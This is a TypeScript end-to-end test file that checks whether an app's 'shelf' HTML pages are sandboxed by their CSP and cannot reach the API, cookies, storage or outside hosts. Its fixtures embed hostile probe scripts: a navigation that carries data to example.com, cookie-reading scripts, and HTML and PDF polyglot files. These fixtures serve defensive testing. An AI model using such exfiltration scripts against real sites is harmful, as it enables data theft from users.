import { afterAll, afterEach, beforeAll, beforeEach, expect, it, vi } from "vitest";
import { chromium, expect as browserExpect, type Browser, type Page } from "@playwright/test";
import { mkdirSync, readFileSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { join, resolve } from "node:path";

vi.mock("../../src/config.js", async () => (await import("../helpers/agent-mocks.js")).configModuleMock());
vi.mock("../../src/workspace/index.js", async () => (await import("../helpers/agent-mocks.js")).workspaceModuleMock());
vi.mock("@anthropic-ai/claude-agent-sdk", async () => (await import("../helpers/agent-mocks.js")).sdkModuleMock());
vi.mock("../../src/logger.js", async () => (await import("../helpers/agent-mocks.js")).loggerModuleMock());

import { Agent, MockChannel, installAgentTestHooks, mockConfig } from "../helpers/agent-harness.js";
import { webPort } from "../helpers/e2e-web.js";
import { WebChannel } from "../../src/channels/web.js";
import { WebSupervisor } from "../../src/web/supervisor.js";
import { watchBus } from "../../src/watch/bus.js";

/**
 * The Shelf's sandbox end to end, against the real web process reading
 * `<workspace>/shelf/`: a page served to an iframe of the app is sandboxed
 * by the response's own CSP (these frames carry no sandbox attribute), so it
 * reaches nothing: no API, no network, no cookie, no storage, not the app,
 * not another shelf item, not another origin. Reverting shelfPageCsp turns
 * these red. (shelf.e2e.ts covers the Shelf page itself.)
 */
installAgentTestHooks();
let agent: Agent;
let browser: Browser;
let page: Page;
let base: string;
let shelf: string;
beforeAll(async () => { browser = await chromium.launch(); });
afterAll(async () => { await browser?.close(); });
beforeEach(async () => {
  watchBus.reset();
  mockConfig.identities = [{ name: "owner", channels: { telegram: "test-owner" }, replyPolicy: "last-active" }];
  shelf = join(mockConfig.workspaceDir, "shelf");
  rmSync(shelf, { recursive: true, force: true });
  agent = new Agent();
  const channel = new WebChannel(mockConfig.owner);
  const supervisor = new WebSupervisor(channel, { ...mockConfig, owner: mockConfig.owner, port: 0 });
  channel.attach(supervisor); agent.addChannel(channel); agent.addChannel(new MockChannel("telegram"));
  await channel.start();
  base = `http://127.0.0.1:${(await webPort(supervisor))}`;
  page = await browser.newPage({ viewport: { width: 1280, height: 820 } });
  // Logged in once; every test then navigates to its hash.
  await page.goto(`${base}/?t=${readFileSync(resolve(mockConfig.tomoHome, "web-token"), "utf8").trim()}`);
  await browserExpect(page.getByRole("textbox", { name: "Message Tomo" })).toBeEnabled();
});
afterEach(async () => { await Promise.all(browser?.contexts().map((context) => context.close()) ?? []); await agent.stop(); rmSync(shelf, { recursive: true, force: true }); });

function put(name: string, body: string, ageS = 0) {
  mkdirSync(shelf, { recursive: true });
  const path = join(shelf, name);
  writeFileSync(path, body);
  const at = Date.now() / 1000 - ageS;
  utimesSync(path, at, at);
}
/** Frames `name` in the app page with a bare iframe (no sandbox attribute: only the response's CSP holds). */
const frame = async (name: string, id = "bare-frame") => {
  await page.evaluate(([src, frameId]) => {
    const bare = document.createElement("iframe");
    bare.id = frameId; bare.src = src;
    document.body.append(bare);
  }, [`/api/v1/shelf/file?name=${encodeURIComponent(name)}`, id] as const);
  return `#${id}`;
};

it("a page is never served outside an iframe of the app", async () => {
  put("tool.html", "<title>T</title><p>secret-ish</p>");
  const direct = await page.goto(`${base}/api/v1/shelf/file?name=tool.html`);
  expect(direct?.status()).toBe(403);
});

it("a page runs sandboxed by its CSP: no API, no network, no cookie, no storage, not the app", async () => {
  put("probe.html", `<!doctype html><title>Probe</title><body>running<script>
    const out = { violations: [] };
    document.addEventListener("securitypolicyviolation", (e) => out.violations.push(e.effectiveDirective));
    out.origin = self.origin;
    try { out.cookie = document.cookie; } catch { out.cookie = "threw"; }
    try { localStorage.setItem("k", "v"); out.storage = "ok"; } catch { out.storage = "threw"; }
    try { out.parent = String(parent.document.title); } catch { out.parent = "threw"; }
    Promise.allSettled([
      fetch("/api/v1/sessions", { headers: { "x-tomo-request": "1" } }),
      fetch("/api/v1/sessions", { credentials: "include", headers: { "x-tomo-request": "1" } }),
      fetch("https://example.com/"),
    ]).then((results) => setTimeout(() => {
      out.fetch = results.map((r) => r.status === "rejected" ? "blocked" : "answered " + r.value.status);
      document.body.textContent = JSON.stringify(out); document.body.dataset.done = "1";
    }, 200));
  </script></body>`);
  const served = page.waitForResponse((r) => r.url().includes("/api/v1/shelf/file?name=probe.html"));
  const selector = await frame("probe.html");
  const csp = (await (await served).allHeaders())["content-security-policy"] ?? "";
  expect(csp).toBe("sandbox allow-scripts allow-forms allow-modals; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; "
    + `img-src data: blob:; media-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors ${base}`);
  const probe = page.frameLocator(selector);
  await browserExpect(probe.locator("body[data-done]")).toBeAttached({ timeout: 10_000 });
  const result = JSON.parse(await probe.locator("body").textContent() ?? "{}") as { origin: string; cookie: string; storage: string; parent: string; fetch: string[]; violations: string[] };
  expect(result.origin).toBe("null");
  expect(["", "threw"]).toContain(result.cookie);
  expect(result.storage).toBe("threw");
  expect(result.parent).toBe("threw");
  expect(result.fetch).toEqual(["blocked", "blocked", "blocked"]);
  // Blocked by the page's own CSP, before anything left the frame.
  expect(result.violations.filter((d) => d === "connect-src")).toHaveLength(3);
  // The app around it is untouched and still signed in.
  expect(await page.evaluate(async () => (await fetch("/api/v1/shelf", { headers: { "x-tomo-request": "1" } })).status)).toBe(200);
});

it("a page cannot navigate itself off this origin to carry data out (the app's frame-src)", async () => {
  const outside: string[] = [];
  await page.context().route("https://example.com/**", (route) => { outside.push(route.request().url()); return route.abort(); });
  put("leak.html", `<!doctype html><title>Leak</title><body>leaking<script>
    setTimeout(() => { location.href = "https://example.com/?data=" + encodeURIComponent("secret"); }, 50);
  </script></body>`);
  const violations = page.evaluate(() => new Promise<string[]>((resolve) => {
    const seen: string[] = [];
    document.addEventListener("securitypolicyviolation", (e) => { seen.push(e.effectiveDirective); resolve(seen); });
    setTimeout(() => resolve(seen), 4_000);
  }));
  await frame("leak.html");
  expect(await violations).toContain("frame-src");
  await page.waitForTimeout(300); // wait-ok: a window in which nothing may reach outside
  expect(outside).toEqual([]);
});

it("a page cannot open another shelf item in its own frame", async () => {
  put("other.html", "<title>Other</title><p id=other>OTHER-PAGE</p>");
  put("hop.html", `<!doctype html><title>Hop</title><body>hop<script>
    setTimeout(() => { location.href = "/api/v1/shelf/file?name=other.html"; }, 50);
  </script></body>`);
  const hop = page.waitForResponse((r) => r.url().includes("name=other.html"));
  const selector = await frame("hop.html");
  // Same origin, so the app's frame-src lets it through; from the page's opaque origin the request is cross-site: refused.
  expect((await hop).status()).toBe(403);
  await browserExpect(page.frameLocator(selector).locator("#other")).toHaveCount(0);
});

it("a file named .pdf is never run as a page in the app's origin by the PDF route", async () => {
  // The PDF route has no sandbox (the browsers' viewers refuse one), so what it serves runs in the app's own
  // origin. An HTML file renamed .pdf, and one that starts like a PDF, must never run there: one is refused
  // (its bytes are not a PDF), the other served as application/pdf with nosniff, which no browser renders as HTML.
  const script = (tag: string) => `<!doctype html><title>${tag}</title><body><script>
    parent.postMessage({ ran: "${tag}", origin: self.origin, cookie: document.cookie }, "*");
    fetch("/api/v1/sessions", { headers: { "x-tomo-request": "1" } }).then((r) => parent.postMessage({ ran: "${tag}", fetched: r.status }, "*"));
  </script></body>`;
  put("renamed.pdf", script("renamed"));
  put("polyglot.pdf", `%PDF-1.4\n${script("polyglot")}`);
  await page.evaluate(() => {
    (window as typeof window & { ran: unknown[] }).ran = [];
    window.addEventListener("message", (e) => (window as typeof window & { ran: unknown[] }).ran.push(e.data));
  });
  const served = (name: string) => page.waitForResponse((r) => r.url().includes(`/api/v1/shelf/pdf?name=${name}`));
  const renamed = served("renamed.pdf");
  // Unsandboxed, as Safari gets it: only the content type and nosniff stand between it and the app's origin.
  const polyglot = page.waitForResponse((r) => r.url().includes("/api/v1/shelf/pdf?name=polyglot.pdf&viewer=webkit"));
  for (const [src, id] of [["renamed.pdf", "renamed"], ["polyglot.pdf&viewer=webkit", "polyglot"]] as const) {
    await page.evaluate(([url, frameId]) => {
      const bare = document.createElement("iframe");
      bare.id = frameId; bare.src = url;
      document.body.append(bare);
    }, [`/api/v1/shelf/pdf?name=${src}`, id] as const);
  }
  expect((await renamed).status()).toBe(404);
  const pdf = await polyglot;
  expect(pdf.status()).toBe(200);
  // Time for a script to run and post, had either frame been a page.
  await page.waitForTimeout(1_000); // wait-ok: a window in which a script would have run and posted
  expect(await page.evaluate(() => (window as typeof window & { ran: unknown[] }).ran)).toEqual([]);
  const headers = await pdf.allHeaders();
  expect(headers["content-type"]).toBe("application/pdf");
  expect(headers["x-content-type-options"]).toBe("nosniff");
  expect(headers["content-security-policy"]).toBe(`default-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors ${base}`);
  // Neither frame holds a page of the app's origin with that script in it.
  for (const id of ["renamed", "polyglot"]) {
    const doc = await page.evaluate((frameId) => {
      try { const d = (document.getElementById(frameId) as HTMLIFrameElement).contentDocument; return d ? { title: d.title, scripts: d.scripts.length } : null; }
      catch { return "cross-origin"; }
    }, id);
    expect(doc === null || doc === "cross-origin" || (doc.title !== id && doc.scripts === 0)).toBe(true);
  }
});
